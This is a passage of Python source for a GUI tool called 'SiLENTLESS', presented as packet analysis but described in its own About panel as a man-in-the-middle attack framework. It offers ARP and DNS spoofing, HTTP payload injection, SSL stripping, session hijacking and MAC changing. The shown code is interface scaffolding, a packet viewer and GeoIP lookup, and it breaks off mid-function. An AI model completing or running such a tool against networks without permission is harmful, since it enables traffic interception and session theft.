import random
import threading
import time
import os
import json
import re
import socket
import platform
import subprocess
import signal
import webbrowser
import ssl
import secrets
import string
import hashlib
from datetime import datetime
import queue
import base64

import os
import queue
import netifaces
import customtkinter as ctk
from cryptography.fernet import Fernet
import requests
import zipfile
from scapy.all import conf

# Third-party Imports
import customtkinter as ctk
from tkinter import messagebox, scrolledtext, Menu
import netifaces
import requests
import dns.resolver
import whois
import nmap
from cryptography.fernet import Fernet
import pyperclip

# Scapy Imports
from scapy.all import (
    ARP, Ether, IP, UDP, TCP, ICMP,
    DNS, DNSQR, DNSRR, Raw, conf,
    srp, send, sniff, get_if_hwaddr,
    arping
)
from scapy.layers import http
from scapy.packet import Packet
from scapy.layers.http import HTTPRequest, HTTPResponse
from scapy.layers.inet import IP, UDP, TCP
from scapy.layers.dns import DNS, DNSQR, DNSRR
from scapy.layers.l2 import ARP, Ether

# ---------- Setup ---------- #
ctk.set_appearance_mode("dark")
ctk.set_default_color_theme("blue")

# ---------- GeoIP & Geolocation ---------- #

LOG_DIR = "logs"
CONFIG_FILE = "config.json"
GEOIP_DB_PATH = os.path.join("GeoLite2", "IP2LOCATION-LITE-DB1.CSV")
PACKET_DIR = "captured_packets"

os.makedirs(LOG_DIR, exist_ok=True)
os.makedirs(os.path.dirname(GEOIP_DB_PATH), exist_ok=True)
os.makedirs(PACKET_DIR, exist_ok=True)

class PacketViewer(ctk.CTkToplevel):
    def __init__(self, parent, packet_data, packet_bytes=None):
        super().__init__(parent)
        self.title("Packet Details")
        self.geometry("1000x700")
        self.packet_data = packet_data
        self.packet_bytes = packet_bytes
        
        self.setup_ui()
        
    def setup_ui(self):
        # Create tabs for different views
        self.tabview = ctk.CTkTabview(self)
        self.tabview.pack(fill="both", expand=True, padx=10, pady=10)
        
        # Summary tab
        self.summary_tab = self.tabview.add("Summary")
        self.setup_summary_tab()
        
        # Hex view tab
        self.hex_tab = self.tabview.add("Hex View")
        self.setup_hex_tab()
        
        # Raw data tab
        self.raw_tab = self.tabview.add("Raw Data")
        self.setup_raw_tab()
        
        # Analysis tab
        self.analysis_tab = self.tabview.add("Analysis")
        self.setup_analysis_tab()
        
        # Buttons frame
        button_frame = ctk.CTkFrame(self)
        button_frame.pack(fill="x", padx=10, pady=5)
        
        ctk.CTkButton(button_frame, text="Copy to Clipboard", command=self.copy_to_clipboard).pack(side="left", padx=5)
        ctk.CTkButton(button_frame, text="Save Packet", command=self.save_packet).pack(side="left", padx=5)
        ctk.CTkButton(button_frame, text="Close", command=self.destroy).pack(side="right", padx=5)
    
    def setup_summary_tab(self):
        text_widget = ctk.CTkTextbox(self.summary_tab, font=("Consolas", 11))
        text_widget.pack(fill="both", expand=True, padx=10, pady=10)
        
        # Display packet summary
        if hasattr(self.packet_data, 'summary'):
            text_widget.insert("1.0", self.packet_data.summary())
        else:
            text_widget.insert("1.0", str(self.packet_data))
        
        text_widget.configure(state="disabled")
    
    def setup_hex_tab(self):
        hex_frame = ctk.CTkFrame(self.hex_tab)
        hex_frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        hex_text = ctk.CTkTextbox(hex_frame, font=("Consolas", 10))
        hex_text.pack(fill="both", expand=True)
        
        if self.packet_bytes:
            # Convert to hex dump format
            hex_dump = self.create_hex_dump(self.packet_bytes)
            hex_text.insert("1.0", hex_dump)
        else:
            hex_text.insert("1.0", "No raw packet data available")
        
        hex_text.configure(state="disabled")
    
    def setup_raw_tab(self):
        raw_frame = ctk.CTkFrame(self.raw_tab)
        raw_frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        raw_text = ctk.CTkTextbox(raw_frame, font=("Consolas", 10))
        raw_text.pack(fill="both", expand=True)
        
        # Show raw packet data
        if self.packet_bytes:
            try:
                raw_text.insert("1.0", self.packet_bytes.hex())
            except:
                raw_text.insert("1.0", "Cannot display raw data")
        else:
            raw_text.insert("1.0", "No raw packet data available")
        
        raw_text.configure(state="disabled")
    
    def setup_analysis_tab(self):
        analysis_frame = ctk.CTkFrame(self.analysis_tab)
        analysis_frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        analysis_text = ctk.CTkTextbox(analysis_frame, font=("Consolas", 10))
        analysis_text.pack(fill="both", expand=True)
        
        # Analyze packet
        analysis = self.analyze_packet()
        analysis_text.insert("1.0", analysis)
        
        analysis_text.configure(state="disabled")
    
    def create_hex_dump(self, data, offset=0, length=16):
        """Create a formatted hex dump"""
        result = []
        for i in range(0, len(data), length):
            # Offset
            line = f"{i + offset:08x}  "
            
            # Hex values
            hex_part = " ".join(f"{b:02x}" for b in data[i:i+length])
            line += hex_part.ljust(length * 3)
            
            # ASCII representation
            ascii_part = "".join(chr(b) if 32 <= b <= 126 else "." for b in data[i:i+length])
            line += f"  |{ascii_part}|"
            
            result.append(line)
        
        return "\n".join(result)
    
    def analyze_packet(self):
        """Analyze the packet and return analysis text"""
        analysis = []
        
        # Basic info
        if hasattr(self.packet_data, 'time'):
            analysis.append(f"Timestamp: {datetime.fromtimestamp(self.packet_data.time).strftime('%Y-%m-%d %H:%M:%S')}")
        
        # Layer analysis
        analysis.append("\n=== LAYER ANALYSIS ===")
        for layer in self.packet_data.layers():
            analysis.append(f"Layer: {layer.__name__}")
        
        # Protocol specific analysis
        if self.packet_data.haslayer(IP):
            ip = self.packet_data[IP]
            analysis.append(f"\n=== IP HEADER ===")
            analysis.append(f"Source: {ip.src} -> Destination: {ip.dst}")
            analysis.append(f"TTL: {ip.ttl}, Protocol: {ip.proto}")
        
        if self.packet_data.haslayer(TCP):
            tcp = self.packet_data[TCP]
            analysis.append(f"\n=== TCP HEADER ===")
            analysis.append(f"Ports: {tcp.sport} -> {tcp.dport}")
            analysis.append(f"Flags: {tcp.flags}")
        
        if self.packet_data.haslayer(UDP):
            udp = self.packet_data[UDP]
            analysis.append(f"\n=== UDP HEADER ===")
            analysis.append(f"Ports: {udp.sport} -> {udp.dport}")
        
        if self.packet_data.haslayer(DNS):
            dns = self.packet_data[DNS]
            analysis.append(f"\n=== DNS ===")
            analysis.append(f"Query ID: {dns.id}")
            if dns.qr == 0:
                analysis.append("Type: Query")
            else:
                analysis.append("Type: Response")
        
        return "\n".join(analysis)
    
    def copy_to_clipboard(self):
        """Copy packet info to clipboard"""
        try:
            if self.packet_bytes:
                pyperclip.copy(self.packet_bytes.hex())
                messagebox.showinfo("Success", "Packet hex data copied to clipboard")
            else:
                pyperclip.copy(str(self.packet_data))
                messagebox.showinfo("Success", "Packet summary copied to clipboard")
        except Exception as e:
            messagebox.showerror("Error", f"Could not copy to clipboard: {e}")
    
    def save_packet(self):
        """Save packet to file"""
        try:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = os.path.join(PACKET_DIR, f"packet_{timestamp}.pcap")
            
            # For simplicity, we'll save as hex for now
            with open(filename, 'w') as f:
                if self.packet_bytes:
                    f.write(self.packet_bytes.hex())
                else:
                    f.write(str(self.packet_data))
            
            messagebox.showinfo("Success", f"Packet saved to {filename}")
        except Exception as e:
            messagebox.showerror("Error", f"Could not save packet: {e}")

class MITMForgeUltimate(ctk.CTk):
    def __init__(self):
        super().__init__()
        self.title("SiLENTLESS - Network Packet Analysis")
        self.geometry("1400x900")

        # ---------------- Attribute ---------------- #
        self.running = False
        self.proxy_process = None
        self.target_mac = None
        self.gateway_mac = None
        self.targets = []
        self.packet_queue = queue.Queue()
        self.encryption_key = Fernet.generate_key()
        self.cipher_suite = Fernet(self.encryption_key)
        self.dns_spoof_rules = {}
        self.http_inject_rules = {}
        self._tags_configured = False
        self.config = {}
        self.log_encrypt = ctk.BooleanVar(value=False)
        self.capture_running = False
        self.geoip_db = []
        self.captured_packets = []  # Store captured packets for analysis
        self.packet_listbox = None  # Will be initialized in setup_ui

        # ---------------- Interface Handling ---------------- #
        try:
            self.iface = conf.iface  # Scapy Default Interface
            if not self.iface:
                gateways = netifaces.gateways()
                self.iface = gateways['default'][netifaces.AF_INET][1]
            self.log(f"[+] Netzwerkinterface gesetzt: {self.iface}", "info")
        except Exception as e:
            self.log(f"[!] Kein Netzwerkinterface gefunden: {e}", "error")
            self.iface = None

        # ---------------- UI & Config ---------------- #
        self.setup_ui()
        self.load_config()

        # GeoIP laden oder automatisch herunterladen
        self.load_geoip_db()

        # Event-Handler für Fenster schließen
        self.protocol("WM_DELETE_WINDOW", self.on_close)

    # ---------------- Logging ---------------- #
    def log(self, message, level="info"):
        print(f"[{level.upper()}] {message}")

    # ---------------- GeoIP ---------------- #
    def load_geoip_db(self):
        try:
            if not os.path.exists(GEOIP_DB_PATH):
                self.log("[!] GeoIP CSV not found, downloading automatically...", "warning")
                self.download_geoip_csv()

            self.log("[+] Loading GeoIP database...", "info")
            with open(GEOIP_DB_PATH, 'r', encoding='utf-8') as f:
                for line in f:
                    parts = line.strip().replace('"', '').split(',')
                    if len(parts) >= 4:
                        start_ip = int(parts[0])
                        end_ip = int(parts[1])
                        country_code = parts[2]
                        country_name = parts[3]
                        self.geoip_db.append((start_ip, end_ip, country_code, country_name))
            self.geoip_db.sort(key=lambda x: x[0])
            self.log(f"[+] GeoIP database loaded with {len(self.geoip_db)} entries", "success")
        except Exception as e:
            self.log(f"[!] Error loading GeoIP database: {e}. Fallback to API enabled.", "error")

    def download_geoip_csv(self):
        url = "https://download.ip2location.com/lite/IP2LOCATION-LITE-DB1.CSV.ZIP"
        zip_path = GEOIP_DB_PATH + ".zip"
        try:
            self.log("[+] Starting download of GeoIP database...", "info")
            r = requests.get(url, stream=True, timeout=10)
            r.raise_for_status()
            with open(zip_path, 'wb') as f:
                for chunk in r.iter_content(chunk_size=8192):
                    f.write(chunk)
            self.log("[+] Download completed, extracting CSV...", "info")

            with zipfile.ZipFile(zip_path, 'r') as zip_ref:
                zip_ref.extractall(os.path.dirname(GEOIP_DB_PATH))
            os.remove(zip_path)
            self.log("[+] GeoIP CSV successfully downloaded and extracted", "success")
        except Exception as e:
            self.log(f"[!] Error downloading GeoIP CSV: {e}", "error")

    # ---------------- IP-Konvertierung ---------------- #
    def ip_to_int(self, ip):
        try:
            octets = ip.split('.')
            if len(octets) != 4:
                return None
            return (int(octets[0]) << 24) + (int(octets[1]) << 16) + (int(octets[2]) << 8) + int(octets[3])
        except:
            return None

    # ---------------- Private IP ---------------- #
    def is_private_ip(self, ip):
        ip_int = self.ip_to_int(ip)
        if ip_int is None:
            return False
        return (
            (ip_int >= self.ip_to_int('10.0.0.0') and ip_int <= self.ip_to_int('10.255.255.255')) or
            (ip_int >= self.ip_to_int('172.16.0.0') and ip_int <= self.ip_to_int('172.31.255.255')) or
            (ip_int >= self.ip_to_int('192.168.0.0') and ip_int <= self.ip_to_int('192.168.255.255')) or
            ip == '127.0.0.1'
        )

    # ---------------- Geolocation ---------------- #
    def get_ip_geolocation(self, ip):
        if self.is_private_ip(ip):
            return "Local Network"

        ip_int = self.ip_to_int(ip)
        if ip_int is None:
            return "Invalid IP"

        low, high = 0, len(self.geoip_db) - 1
        while low <= high:
            mid = (low + high) // 2
            start_ip, end_ip, country_code, country_name = self.geoip_db[mid]
            if start_ip <= ip_int <= end_ip:
                return f"{country_name} ({country_code})"
            elif ip_int < start_ip:
                high = mid - 1
            else:
                low = mid + 1

        return self.get_ip_geolocation_api(ip)

    def get_ip_geolocation_api(self, ip):
        try:
            response = requests.get(f"http://ip-api.com/json/{ip}", timeout=3).json()
            if response.get('status') == 'success':
                city = response.get('city', 'Unknown')
                country = response.get('country', 'Unknown')
                return f"{city}, {country}"
            return "Location unknown"
        except:
            return "Geolocation unavailable"

    def load_config(self):
        """Load configuration from file with error handling"""
        # Set default config values
        self.config = {
            'interface': conf.iface.name if hasattr(conf.iface, 'name') else str(conf.iface),
            'theme': 'dark',
            'log_encrypt': False
        }
        
        try:
            if os.path.exists(CONFIG_FILE):
                with open(CONFIG_FILE, 'r') as f:
                    loaded_config = json.load(f)
                    self.config.update(loaded_config)
                
                # Update interface if it exists in config
                if 'interface' in self.config:
                    # Convert interface name to actual interface object
                    available_ifaces = self.get_network_interfaces()
                    if self.config['interface'] in available_ifaces:
                        self.iface = self.config['interface']
                        self.interface_label.configure(text=f"Interface: {self.iface}")
                    
            self.log("[+] Configuration loaded", "success")
        except json.JSONDecodeError:
            self.log("[!] Config file is corrupt, creating new one", "warning")
            self.save_config()  # Create fresh config file
        except Exception as e:
            self.log(f"[!] Error loading config: {e}", "error")
            self.save_config()  # Create fresh config file

    def save_config(self):
        """Save current configuration to file"""
        try:
            # Prepare serializable config data
            config_data = {
                'interface': self.iface.name if hasattr(self.iface, 'name') else str(self.iface),
                'theme': ctk.get_appearance_mode().lower(),
                'log_encrypt': self.log_encrypt.get()
            }
            
            with open(CONFIG_FILE, 'w') as f:
                json.dump(config_data, f, indent=4)
                
            self.log("[+] Configuration saved", "success")
        except Exception as e:
            self.log(f"[!] Error saving config: {e}", "error")

    def get_network_interfaces(self):
        """Get list of available network interfaces"""
        try:
            return list(conf.ifaces.keys())
        except:
            return ["eth0", "wlan0", "lo"]  # Fallback list

    def get_local_ip(self):
        """Get local IP address"""
        try:
            # Try to get IP from socket connection
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except:
            try:
                # Alternative method using hostname
                hostname = socket.gethostname()
                return socket.gethostbyname(hostname)
            except:
                return "Unknown"

    def get_local_mac(self):
        """Get local MAC address"""
        try:
            if self.iface:
                return get_if_hwaddr(self.iface)
            
            # Fallback method
            for interface in netifaces.interfaces():
                addrs = netifaces.ifaddresses(interface)
                if netifaces.AF_LINK in addrs:
                    return addrs[netifaces.AF_LINK][0]['addr']
            return "Unknown"
        except:
            return "Unknown"

    def setup_ui(self):
        """Initialize all UI components"""
        # Create the logbox first before any methods might try to use it
        self.tabview = ctk.CTkTabview(self)
        self.tabview.pack(pady=10, padx=10, fill="both", expand=True)
        
        # Create tabs
        self.tab_main = self.tabview.add("Main")
        self.tab_advanced = self.tabview.add("Advanced")
        self.tab_tools = self.tabview.add("Tools")
        self.tab_packets = self.tabview.add("Packet Analysis")
        self.tab_settings = self.tabview.add("Settings")
        
        # Setup each tab
        self.setup_main_tab()
        self.setup_advanced_tab()
        self.setup_tools_tab()
        self.setup_packet_analysis_tab()
        self.setup_settings_tab()

    def setup_main_tab(self):
        """Setup the main tab with controls and logging"""
        frame = ctk.CTkFrame(self.tab_main)
        frame.pack(pady=10, padx=10, fill="both", expand=True)
        
        # Title
        ctk.CTkLabel(frame, 
                    text="SiLENTLESS - Network Packet Analysis", 
                    font=("Arial", 24, "bold")).pack(pady=20)

        # Network info
        info_frame = ctk.CTkFrame(frame)
        info_frame.pack(pady=10, fill="x")
        
        self.interface_label = ctk.CTkLabel(info_frame, text=f"Interface: {self.iface}")
        self.interface_label.pack(side="left", padx=10)
        
        # Get and display local IP
        local_ip = self.get_local_ip()
        self.ip_label = ctk.CTkLabel(info_frame, text=f"IP: {local_ip}")
        self.ip_label.pack(side="left", padx=10)
        
        # Get and display local MAC
        local_mac = self.get_local_mac()
        self.mac_label = ctk.CTkLabel(info_frame, text=f"MAC: {local_mac}")
        self.mac_label.pack(side="left", padx=10)

        # Target selection
        target_frame = ctk.CTkFrame(frame)
        target_frame.pack(pady=10, fill="x")
        
        self.gateway_ip = ctk.CTkEntry(target_frame, placeholder_text="Gateway IP", width=200)
        self.gateway_ip.pack(side="left", padx=5)
        
        self.scan_button = ctk.CTkButton(target_frame, text="🔍 Scan Network", 
                                       command=self.scan_network, width=150)
        self.scan_button.pack(side="left", padx=5)
        
        self.target_menu = ctk.CTkComboBox(target_frame, values=[], width=200)
        self.target_menu.pack(side="left", padx=5)
        
        self.mac_entry = ctk.CTkEntry(target_frame, placeholder_text="Target MAC", width=200)
        self.mac_entry.pack(side="left", padx=5)

        # Controls
        ctrl_frame = ctk.CTkFrame(frame)
        ctrl_frame.pack(pady=10, fill="x")
        
        self.start_button = ctk.CTkButton(ctrl_frame, text="Start MITM Attack", 
                                         command=self.toggle_attack, width=150)
        self.start_button.pack(side="left", padx=5)
        
        self.save_button = ctk.CTkButton(ctrl_frame, text="💾 Save Log", 
                                       command=self.save_log, width=100)
        self.save_button.pack(side="left", padx=5)
        
        self.clear_button = ctk.CTkButton(ctrl_frame, text="🧹 Clear Log", 
                                        command=self.clear_log, width=100)
        self.clear_button.pack(side="left", padx=5)

        # Log area
        log_frame = ctk.CTkFrame(frame)
        log_frame.pack(pady=10, fill="both", expand=True)
        
        self.logbox = ctk.CTkTextbox(log_frame, height=400, font=("Consolas", 12), wrap="word")
        scrollbar = ctk.CTkScrollbar(log_frame, command=self.logbox.yview)
        
        # Using grid for textbox and scrollbar
        self.logbox.grid(row=0, column=0, sticky="nsew")
        scrollbar.grid(row=0, column=1, sticky="ns")
        
        log_frame.grid_rowconfigure(0, weight=1)
        log_frame.grid_columnconfigure(0, weight=1)
        
        self.logbox.configure(yscrollcommand=scrollbar.set)
        
        # Add right-click menu to logbox
        self.setup_logbox_context_menu()

    def setup_advanced_tab(self):
        """Setup the Advanced tab with attack options"""
        frame = ctk.CTkFrame(self.tab_advanced)
        frame.pack(pady=10, padx=10, fill="both", expand=True)
        
        # Attack options
        options_frame = ctk.CTkFrame(frame)
        options_frame.pack(pady=10, fill="x")
        
        self.dns_spoof = ctk.CTkCheckBox(options_frame, text="DNS Spoofing")
        self.dns_spoof.pack(side="left", padx=10)
        
        self.http_inject = ctk.CTkCheckBox(options_frame, text="HTTP Injection")
        self.http_inject.pack(side="left", padx=10)
        
        self.ssl_strip = ctk.CTkCheckBox(options_frame, text="SSL Strip")
        self.ssl_strip.pack(side="left", padx=10)
        
        self.session_hijack = ctk.CTkCheckBox(options_frame, text="Session Hijacking")
        self.session_hijack.pack(side="left", padx=10)
        
        # DNS Spoofing Rules
        dns_frame = ctk.CTkFrame(frame)
        dns_frame.pack(pady=10, fill="x")
        
        ctk.CTkLabel(dns_frame, text="DNS Spoof Rules").pack(pady=5)
        
        self.dns_domain = ctk.CTkEntry(dns_frame, placeholder_text="Domain to spoif", width=200)
        self.dns_domain.pack(side="left", padx=5)
        
        self.dns_ip = ctk.CTkEntry(dns_frame, placeholder_text="Redirect to IP", width=200)
        self.dns_ip.pack(side="left", padx=5)
        
        self.dns_add_btn = ctk.CTkButton(dns_frame, text="Add Rule", 
                                        command=self.add_dns_spoof_rule, width=100)
        self.dns_add_btn.pack(side="left", padx=5)

        # HTTP Injection Rules
        http_frame = ctk.CTkFrame(frame)
        http_frame.pack(pady=10, fill="x")
        
        ctk.CTkLabel(http_frame, text="HTTP Injection Rules").pack(pady=5)
        
        self.http_url = ctk.CTkEntry(http_frame, placeholder_text="URL pattern", width=200)
        self.http_url.pack(side="left", padx=5)
        
        self.http_payload = ctk.CTkEntry(http_frame, placeholder_text="Payload to inject", width=200)
        self.http_payload.pack(side="left", padx=5)
        
        self.http_add_btn = ctk.CTkButton(http_frame, text="Add Rule", 
                                        command=self.add_http_injection_rule, width=100)
        self.http_add_btn.pack(side="left", padx=5)

    def setup_tools_tab(self):
        """Setup the Tools tab with various utilities"""
        frame = ctk.CTkFrame(self.tab_tools)
        frame.pack(pady=10, padx=10, fill="both", expand=True)
        
        # Network Tools
        tools_frame = ctk.CTkFrame(frame)
        tools_frame.pack(pady=10, fill="x")
        
        # Port Scan
        scan_frame = ctk.CTkFrame(tools_frame)
        scan_frame.pack(pady=5, fill="x")
        
        self.scan_btn = ctk.CTkButton(scan_frame, text="Port Scan", 
                                     command=self.run_port_scan, width=150)
        self.scan_btn.pack(side="left", padx=5)
        
        # WHOIS Lookup
        whois_frame = ctk.CTkFrame(tools_frame)
        whois_frame.pack(pady=5, fill="x")
        
        self.whois_btn = ctk.CTkButton(whois_frame, text="WHOIS Lookup", 
                                      command=self.run_whois, width=150)
        self.whois_btn.pack(side="left", padx=5)
        
        # DNS Lookup
        dns_frame = ctk.CTkFrame(tools_frame)
        dns_frame.pack(pady=5, fill="x")
        
        self.dns_btn = ctk.CTkButton(dns_frame, text="DNS Lookup", 
                                    command=self.run_dns_lookup, width=150)
        self.dns_btn.pack(side="left", padx=5)
        
        # Ping
        ping_frame = ctk.CTkFrame(tools_frame)
        ping_frame.pack(pady=5, fill="x")
        
        self.ping_btn = ctk.CTkButton(ping_frame, text="Ping", 
                                     command=self.run_ping, width=150)
        self.ping_btn.pack(side="left", padx=5)
        
        # MAC Changer
        mac_frame = ctk.CTkFrame(tools_frame)
        mac_frame.pack(pady=5, fill="x")
        
        self.new_mac = ctk.CTkEntry(mac_frame, placeholder_text="New MAC Address", width=200)
        self.new_mac.pack(side="left", padx=5)
        
        self.mac_random_btn = ctk.CTkButton(mac_frame, text="Random MAC", 
                                           command=self.random_mac_address, width=100)
        self.mac_random_btn.pack(side="left", padx=5)
        
        self.mac_change_btn = ctk.CTkButton(mac_frame, text="Change MAC", 
                                           command=self.change_mac_address, width=100)
        self.mac_change_btn.pack(side="left", padx=5)
        
        # Packet Crafting
        craft_frame = ctk.CTkFrame(frame)
        craft_frame.pack(pady=10, fill="x")
        
        ctk.CTkLabel(craft_frame, text="Custom Packet Crafting").pack(pady=5)
        
        # Protocol selection
        proto_frame = ctk.CTkFrame(craft_frame)
        proto_frame.pack(pady=5, fill="x")
        
        self.packet_proto = ctk.CTkComboBox(proto_frame, 
                                          values=["TCP", "UDP", "ICMP", "ARP"], 
                                          width=100)
        self.packet_proto.pack(side="left", padx=5)
        
        # Source and destination
        src_dst_frame = ctk.CTkFrame(craft_frame)
        src_dst_frame.pack(pady=5, fill="x")
        
        self.packet_src = ctk.CTkEntry(src_dst_frame, placeholder_text="Source IP", width=200)
        self.packet_src.pack(side="left", padx=5)
        
        self.packet_dst = ctk.CTkEntry(src_dst_frame, placeholder_text="Destination IP", width=200)
        self.packet_dst.pack(side="left", padx=5)
        
        # Payload and send button
        payload_frame = ctk.CTkFrame(craft_frame)
        payload_frame.pack(pady=5, fill="x")
        
        self.packet_payload = ctk.CTkEntry(payload_frame, placeholder_text="Payload", width=300)
        self.packet_payload.pack(side="left", padx=5)
        
        self.packet_send_btn = ctk.CTkButton(payload_frame, text="Send Packet", 
                                           command=self.send_custom_packet, width=100)
        self.packet_send_btn.pack(side="left", padx=5)
        
        # Packet Capture
        capture_frame = ctk.CTkFrame(frame)
        capture_frame.pack(pady=10, fill="x")
        
        ctk.CTkLabel(capture_frame, text="Packet Capture").pack(pady=5)
        
        filter_frame = ctk.CTkFrame(capture_frame)
        filter_frame.pack(pady=5, fill="x")
        
        self.pcap_filter = ctk.CTkEntry(filter_frame, placeholder_text="BPF Filter", width=300)
        self.pcap_filter.pack(side="left", padx=5)
        
        self.pcap_start_btn = ctk.CTkButton(filter_frame, text="Start Capture", 
                                          command=self.start_packet_capture, width=100)
        self.pcap_start_btn.pack(side="left", padx=5)
        
        self.pcap_stop_btn = ctk.CTkButton(filter_frame, text="Stop Capture", 
                                          command=self.stop_packet_capture, width=100)
        self.pcap_stop_btn.pack(side="left", padx=5)
        
        # Capture output
        self.tools_output = ctk.CTkTextbox(frame, height=200, font=("Consolas", 10))
        self.tools_output.pack(pady=10, fill="both", expand=True)

    def setup_settings_tab(self):
        """Setup the Settings tab with configuration options"""
        frame = ctk.CTkFrame(self.tab_settings)
        frame.pack(pady=10, padx=10, fill="both", expand=True)
        
        # Interface selection
        iface_frame = ctk.CTkFrame(frame)
        iface_frame.pack(pady=10, fill="x")
        
        ctk.CTkLabel(iface_frame, text="Network Interface").pack(pady=5)
        
        self.iface_menu = ctk.CTkComboBox(iface_frame, 
                                         values=self.get_network_interfaces(),
                                         width=300)
        self.iface_menu.pack(side="left", padx=5)
        self.iface_menu.set(self.iface)
        
        self.iface_save_btn = ctk.CTkButton(iface_frame, text="Save", 
                                           command=self.save_interface, width=100)
        self.iface_save_btn.pack(side="left", padx=5)
        
        # Theme selection
        theme_frame = ctk.CTkFrame(frame)
        theme_frame.pack(pady=10, fill="x")
        
        ctk.CTkLabel(theme_frame, text="Appearance Mode").pack(pady=5)
        
        self.theme_menu = ctk.CTkComboBox(theme_frame, 
                                        values=["Dark", "Light", "System"],
                                        width=300)
        self.theme_menu.pack(side="left", padx=5)
        self.theme_menu.set(ctk.get_appearance_mode().capitalize())
        
        self.theme_apply_btn = ctk.CTkButton(theme_frame, text="Apply", 
                                            command=self.apply_theme, width=100)
        self.theme_apply_btn.pack(side="left", padx=5)
        
        # Security settings
        security_frame = ctk.CTkFrame(frame)
        security_frame.pack(pady=10, fill="x")
        
        ctk.CTkLabel(security_frame, text="Security Settings").pack(pady=5)
        
        self.log_encrypt_cb = ctk.CTkCheckBox(security_frame, text="Encrypt Log Files", 
                                             variable=self.log_encrypt)
        self.log_encrypt_cb.pack(side="left", padx=5)
        
        self.security_apply_btn = ctk.CTkButton(security_frame, text="Apply Settings", 
                                              command=self.apply_security_settings, width=150)
        self.security_apply_btn.pack(side="left", padx=5)

        # About section
        about_frame = ctk.CTkFrame(frame, corner_radius=20, fg_color="#1f1f1f")
        about_frame.pack(pady=25, padx=25, fill="x")

        # Überschrift zentriert & modern
        ctk.CTkLabel(
            about_frame,
            text="⚡ SiLENTLESS - Network Packet Analysis Framework ⚡\nVersion 1.0",
            font=("Segoe UI", 20, "bold"),
            text_color="#00e0ff",
            anchor="center",
            justify="center"
        ).pack(pady=(20, 10))

        # Untertitel / Beschreibung
        ctk.CTkLabel(
            about_frame,
            text="Advanced Man-in-the-Middle Attack Framework",
            font=("Segoe UI", 14, "italic"),
            text_color="gray",
            anchor="center",
            justify="center"
        ).pack(pady=(0, 15))

        # Entwicklername
        ctk.CTkLabel(
            about_frame,
            text="Developer: fzer0x",
            font=("Segoe UI", 13, "bold"),
            text_color="#ffffff",
            anchor="center",
            justify="center"
        ).pack(pady=(0, 15))

        # Features als Liste (mittig)
        features = [
            "• ARP Spoofing",
            "• DNS Spoofing",
            "• HTTP Injection",
            "• Packet Sniffing",
            "• Session Hijacking",
            "• Network Scanning Tools",
            "• Packet Crafting"
        ]
        features_text = "\n".join(features)

        ctk.CTkLabel(
            about_frame,
            text="Features:\n" + features_text,
            font=("Consolas", 13),
            text_color="#ffffff",
            justify="center",
            anchor="center",
            wraplength=520
        ).pack(padx=20, pady=15)

        # Discord + GitHub Buttons
        button_frame = ctk.CTkFrame(about_frame, fg_color="transparent")
        button_frame.pack(pady=(10, 20))

        discord_button = ctk.CTkButton(
            button_frame,
            text="Join Discord",
            font=("Segoe UI", 12, "bold"),
            fg_color="#7289DA",
            hover_color="#5b6eae",
            command=lambda: webbrowser.open_new("https://discord.gg/dDzZkCj95D")
        )
        discord_button.pack(side="left", padx=10)

        github_button = ctk.CTkButton(
            button_frame,
            text="GitHub",
            font=("Segoe UI", 12, "bold"),
            fg_color="#8a2be2",       # Lila
            hover_color="#a64ef0",    # Hellere Lila beim Hover
            text_color="#ffffff",      # Weiße Schrift
            command=lambda: webbrowser.open_new("https://github.com/fzer0x")
        )
        github_button.pack(side="left", padx=10)

        # Hinweis am Ende
        ctk.CTkLabel(
            about_frame,
            text="⚠ Developed for educational and security testing purposes only.\n"
                "Use responsibly and only on networks you have permission to test.",
            font=("Segoe UI", 12),
            text_color="orange",
            justify="center",
            anchor="center",
            wraplength=520
        ).pack(pady=(0, 20))


    def log(self, msg, level="info"):
        """Improved logging with colors"""
        if not hasattr(self, 'logbox'):
            return  # Skip if logbox isn't initialized yet
            
        colors = {
            "info": "white",
            "warning": "orange",
            "error": "red",
            "success": "light green",
            "highlight": "cyan"
        }
        timestamp = datetime.now().strftime("%H:%M:%S")
        
        self.logbox.insert("end", f"[{timestamp}] ", "time")
        self.logbox.insert("end", f"{msg}\n", level)
        
        # Configure tags if not already done
        if not self._tags_configured:
            for level, color in colors.items():
                self.logbox.tag_config(level, foreground=color)
            self.logbox.tag_config("time", foreground="gray")
            self._tags_configured = True
            
        self.logbox.see("end")

    def clear_log(self):
        """Clear the log display"""
        self.logbox.delete("1.0", "end")

    def save_log(self):
        """Save the current log to a file"""
        filename = f"{LOG_DIR}/log_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        try:
            content = self.logbox.get("1.0", "end")
            if self.log_encrypt.get():
                content = self.cipher_suite.encrypt(content.encode()).decode()
            with open(filename, "w") as f:
                f.write(content)
            self.log(f"[+] Log saved to {filename}", "success")
        except Exception as e:
            self.log(f"[!] Error saving log: {e}", "error")    

    def setup_logbox_context_menu(self):
        """Add right-click context menu to logbox"""
        self.logbox_menu = Menu(self.logbox, tearoff=0)
        self.logbox_menu.add_command(label="Copy", command=self.copy_log_selection)
        self.logbox_menu.add_command(label="Clear", command=self.clear_log)
        self.logbox_menu.add_separator()
        self.logbox_menu.add_command(label="Find", command=self.find_in_log)
        
        # Bind right-click to show menu
        self.logbox.bind("<Button-3>", self.show_logbox_menu)

    def show_logbox_menu(self, event):
        """Show context menu on right-click"""
        try:
            self.logbox_menu.tk_popup(event.x_root, event.y_root)
        finally:
            self.logbox_menu.grab_release()

    def copy_log_selection(self):
        """Copy selected text from logbox"""
        try:
            selected = self.logbox.get("sel.first", "sel.last")
            if selected:
                pyperclip.copy(selected)
                self.log("[+] Selection copied to clipboard", "success")
        except:
            self.log("[!] No text selected", "error")

    def find_in_log(self):
        """Open find dialog for logbox"""
        find_window = ctk.CTkToplevel(self)
        find_window.title("Find in Log")
        find_window.geometry("300x100")
        
        ctk.CTkLabel(find_window, text="Search for:").pack(pady=5)
        search_entry = ctk.CTkEntry(find_window, width=250)
        search_entry.pack(pady=5)
        
        def do_search():
            search_text = search_entry.get()
            if search_text:
                # Simple search implementation
                content = self.logbox.get("1.0", "end")
                if search_text in content:
                    self.logbox.tag_remove("search", "1.0", "end")
                    start_pos = "1.0"
                    while True:
